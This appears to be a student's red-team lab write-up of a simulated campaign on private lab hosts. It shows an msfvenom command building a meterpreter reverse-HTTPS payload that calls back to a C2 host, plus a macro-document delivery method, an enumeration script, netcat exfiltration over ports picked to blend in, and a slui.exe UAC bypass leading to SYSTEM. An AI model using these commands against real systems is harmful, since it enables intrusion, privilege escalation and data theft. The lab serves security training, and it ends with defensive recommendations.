# Phase 0/1: Initial Access & Payload Deployment / RAT development
For this phase, I chose to use the Malicious Document Deployment. First I created a rat using the meterpreter reverse_https module, using port 25565 as it is a high port, and is used somewhat commonly (minecraft servers) using the following command `msfvenom -p windows/x86/meterpreter/reverse_https LHOST=10.0.17.29 LPORT=25565 -f exe > rat_25565.exe﻿﻿`. Following, I setup msfconsole with the following
```
msfconsole -q
use windows/x86/meterpreter/reverse_https
set LPORT 25565
set LHOST 10.0.17.29
execute -j
```
After which i setup the malicious payload, which in this case was the malicious document. For this document, I largely used the same format as the one studied in Initial Access and Execution, in which using the defined AutoRun macro I was able to fetch the executable from the c2 server and start the rat by opening the document normally. In a real situation this could be a malicious actor adding this payload to an email with an important document to be opened.  Below is proof of execution, namely by the document requesting the payload (top section), meterpreter noticing the new session, and information about the session id.
<img width="1167" height="700" alt="image" src="https://github.com/user-attachments/assets/e61b6755-971e-47b8-8403-128c2e8663f3" />
From the provided captured output of `sessions`, the following information is given about each session
| Session ID | Name | Type | Information | Connection |
| --- | --- | --- | --- | --- |
| 4 | |         meterpreter x64/windows | DESKTOP-64LA2VE\champuser @ DESKTOP-64LA2VE | 10.0.17.29:25565 -> 10.0.17.33:49904 (10.0.17.33)|
| unique session id | name of the session if given | what kind of session this is; so in this case, lists that it's a 64bit meterpreter binary runninhg on windows | Information about the user connected to this session & hostname | information regarding the network connection (source ip:port -> destination ip:port) |
# Phase 2: Host Enumeration & Data Staging 
| module used | command issued | information gathered | Screenshot |
| --- | --- | --- | --- |
| enum_logged_on_users | `run post/windows/gather/enum_logged_on_users` | gives me more information about any currently active users |<img width="1115" height="477" alt="image" src="https://github.com/user-attachments/assets/d4a7252e-935f-4fe4-b103-2746ff6dcac5" /> |
| enum_applications | `run post/windows/gather/enum_applications` | gives me a list of all installed applications, or possible attack surfaces. | <img width="1115" height="637" alt="image" src="https://github.com/user-attachments/assets/db31db79-2ba5-4a68-9c33-830eb74983c8" /> |
| enum_devices | `run post/windows/gather/enum_devices` | gives me information about the target device | <img width="1115" height="80" alt="image" src="https://github.com/user-attachments/assets/68df3370-446e-410c-9f9a-27a3b92f5980" /> |
| gather_env | `run post/multi/gather/env` | lists the current enviroment variables for current user |  <img width="1115" height="528" alt="image" src="https://github.com/user-attachments/assets/509219f0-d6cf-4df3-8fb7-1c007c7b5561" /> |
| enum_hostfile | ` run post/windows/gather/enum_hostfile` | get current contents of hostfile |  <img width="1115" height="63" alt="image" src="https://github.com/user-attachments/assets/ef728232-875d-4cdd-85bc-503710050f03" /> |
| local_exploit_suggester | `post/multi/recon/local_exploit_suggester` | suggests possible exploits |  <img width="1347" height="928" alt="image" src="https://github.com/user-attachments/assets/04cb012f-a090-4847-93f1-82ee85c3b74c" /> |

## Enumeration Script 
The enumeration script that I used gathers the following:
| Command | What it's gathering |
| --- | --- |
| `whoami /all > C:\temp\whoami.log 2>&1` | information about the user |
| `tasklist > C:\temp\processes.log 2>&1` | current processes |
| `netstat > C:\temp\conn.log 2>&1` | current connections |
| `net start > C:\temp\services.log 2>&1` | current running services | 
| `net user > C:\temp\users.log 2>&1` | all users | 
| `net localgroup > C:\temp\groups.log 2>&1` | all groups |
| `net localgroup "Administrators" > C:\temp\admin_members.log 2>&1` | all members of the Administrator Group |
| `ipconfig /all > C:\temp\net.log 2>&1` | current configuration of all network interfaces | 
| `netsh advfirewall firewall show rule name=all > C:\temp\firewall_rules.log 2>&1` | all current firewall rules |
| `arp -a > C:\temp\arptable.log 2>&1` | current arp table | 
| `net sessions > C:\temp\smb_sess.log 2>&1` | any active smb sessions | 
| `systeminfo > C:\temp\sysinfo.log 2>&1` | information about the host | 
| `quser > C:\temp\rdp_sess 2>&1` | any active rdp sessions | 
| `route.exe print > C:\temp\routes.log 2>&1` | list all current routes |
| `sc.exe queryex type=driver > C:\temp\drivers.log 2>&1` | status and information about all drivers |
| `sc.exe queryex type=service status=all > C:\temp\service_ex.log 2>&1` | get extended information about active services | 
| `wmic.exe product get name > C:\temp\products.log 2>&1` | all installed products | 

For compression, I used tar to compress to a tar.gz using `tar -caf enums.tar.gz "C:\temp\*.log`.


# Phase 3: Non-Standard Data Exfil
For exfiltration, I ended up resorting to using netcat  due to my initial use of ports 25565 and 19132, which are (somewhat) commonly used udp ports for minecraft servers (but also due to time constraints). The traffic therefore can blend in. Obviously, an organization can block any uneccessary port usage, and only allow those required for usage & preform DPI to verify the packets match typical usage. 
To decompress on the C2 after exfil, I first ensure the hashes match and then extract the archive using `tar xvpf exfil.tar.gz`. I use the x,v,p, and f flags to extract the files from the archive verbosely whilst preserving permissions (nothing special here, it's just my habit).

<img width="1115" height="1192" alt="image" src="https://github.com/user-attachments/assets/db49a9a0-39e0-4025-9b47-43c7959b3540" />


# Phase 4: Local Privilege Escalation
Based off of the enumeration of possible exploitation by using the `post/multi/recon/local_exploit_suggester` metasploit module, I decided to use the `exploit/windows/local/bypassuac_sluihijack` module to exploit and attempt privilege escalation.
## Bypass UAC Slui hijack
The LPE vulnurability that I used exploits the slui.exe utility, and how it's an auto-elevating utility. slui.exe is the Windows Software Licencing User Interface, and is used to help with the proper licensing of Windows. Due to how the utility works, it reads the `HKCU\Software\Classes\exefile\shell\open` registry entry to execute at a higher level. Registry permissions will allow for users to access/modify the HKEY_CURRENT_USER hive, which means that a malicious actor can modify the HKCU\Software\Classes\exefile\shell\open entry to something like cmd.exe to spawn a new terminal with elevated permissions. Within my instance, instead of spawning a basic cli, I have the registry open a new reverse shell that connects back to my C2 server. From there, it spawns a shell of the current user with some elevated permissions (critically SeImpersonatePrivilege). Using metasploit, I can then utilize the builtin getsystem module to attempt to gain a shell running as SYSTEM. To elevate, metasploit uses creates a pipe and waits for a system service to  attach itself to it, and use the NamedPipeClientImpersonation to give the pipe (our shell) a duplicatable token of the client who connects to it (SYSTEM). Then, we are able to spawn a new process using that duplicated token, which requires the SeImpersonatePrivilege privilege. 
### Flowchart of execution:
<img width="1706" height="1353" alt="Untitled drawing(1)" src="https://github.com/user-attachments/assets/3c819e7d-b7d3-430c-bdef-fd3cb02f62b4" />

### Proof of System access:
<img width="1347" height="564" alt="image" src="https://github.com/user-attachments/assets/7147e92a-902f-4962-a26b-a3ddb76cb956" />
 
# Phase 5: Log Analysis & Detection Evasion Review 
Unfortunately do to time constraints and possibly missed instructions, sysmon was not installed or active during the campaign, therefore, no logs were available to be analyzed. However, going off of what is known about my method of LPE, the most likely executions that were detectable was the execution of slui.exe, the modification of the registry, and subsequent spawning of the reverse shell from slui.exe. This comes from the fact that the slui bypass method is well documented and was patched in later versions of windows. 


# Reccomendations:
1. Implement stronger MSOffice execution policies to limit macro execution.
2. Enable / Increase logging capabilities to allow for detection
3. Update UAC to prevent bypass via the slui.exe method.
